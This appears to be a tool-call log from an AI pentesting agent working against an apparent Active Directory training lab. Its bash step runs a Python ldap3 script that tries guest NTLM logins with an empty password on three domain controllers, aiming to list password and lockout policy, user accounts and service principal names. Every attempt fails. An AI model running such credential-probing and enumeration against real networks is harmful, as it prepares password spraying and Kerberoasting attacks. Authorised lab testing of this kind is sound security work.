# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3N6K6HCcGmvOhsZt8hzePe2AU9d
- **Identifier**: ldap_guest_ntlm_bind_enum

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: "0"
accepted_exit_codes: ""
command: |-
    python3 - <<'PY'
    from ldap3 import Server, Connection, NTLM, BASE, SUBTREE
    combos=[('NORTH','guest','','192.168.56.11'),('ESSOS','guest','','192.168.56.12'),('SEVENKINGDOMS','guest','','192.168.56.10')]
    for dom,u,pw,ip in combos:
        print('='*25, f'{dom}\\{u} @ {ip}')
        try:
            s=Server(ip, port=389, get_info=None, connect_timeout=8)
            c=Connection(s, user=f'{dom}\\{u}', password=pw, authentication=NTLM, receive_timeout=10)
            print('  bind:', c.bind(), c.result.get('description'), c.result.get('message'))
            if not c.bound: continue
            c.search(search_base='', search_filter='(objectClass=*)', search_scope=BASE, attributes=['defaultNamingContext','dnsHostName'])
            for e in c.entries: print('  rootDSE:', e['defaultNamingContext'].value)
            base=e['defaultNamingContext'].value
            c.search(search_base=base, search_filter='(objectClass=domain)', search_scope=BASE, attributes=['minPwdLength','pwdHistoryLength','pwdProperties','lockoutThreshold','lockoutDuration','maxPwdAge','msDS-MaximumPasswordAge','msDS-LockoutThreshold','msDS-PasswordComplexityEnabled'])
            for e in c.entries:
                print('  pwdpolicy:', {a: e[a].value for a in e.entry_attributes})
            c.search(search_base=base, search_filter='(&(objectCategory=person)(objectClass=user))', search_scope=SUBTREE, attributes=['sAMAccountName','userAccountControl','servicePrincipalName','memberOf'], size_limit=500)
            print('  users:', len(c.entries), c.result.get('description'))
            for e in c.entries[:60]:
                spn=e['servicePrincipalName'].value if 'servicePrincipalName' in e.entry_attributes else None
                print('   -', e['sAMAccountName'].value, 'UAC=', e['userAccountControl'].value, ('SPN='+str(spn)) if spn else '')
            c.unbind()
        except Exception as e:
            print('  ERROR', type(e).__name__, e)
    PY
runtime_id: ccc166f6-9330-4867-993e-9ea64b33c2e7
shell: ""
timeout: 150
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0
  ],
  "duration_ms": 161,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 150 seconds timeout
[info] Stdout(stream):
========================= NORTH\guest @ 192.168.56.11
  ERROR LDAPUnknownAuthenticationMethodError NTLM needs domain\username and a password
========================= ESSOS\guest @ 192.168.56.12
  ERROR LDAPUnknownAuthenticationMethodError NTLM needs domain\username and a password
========================= SEVENKINGDOMS\guest @ 192.168.56.10
  ERROR LDAPUnknownAuthenticationMethodError NTLM needs domain\username and a password

[info] Process observation complete in 161ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/15_bash_ldap_guest_ntlm_bind_enum/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/15_bash_ldap_guest_ntlm_bind_enum/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/15_bash_ldap_guest_ntlm_bind_enum/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/15_bash_ldap_guest_ntlm_bind_enum/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/15_bash_ldap_guest_ntlm_bind_enum/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/15_bash_ldap_guest_ntlm_bind_enum/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/15_bash_ldap_guest_ntlm_bind_enum/manifest.json)
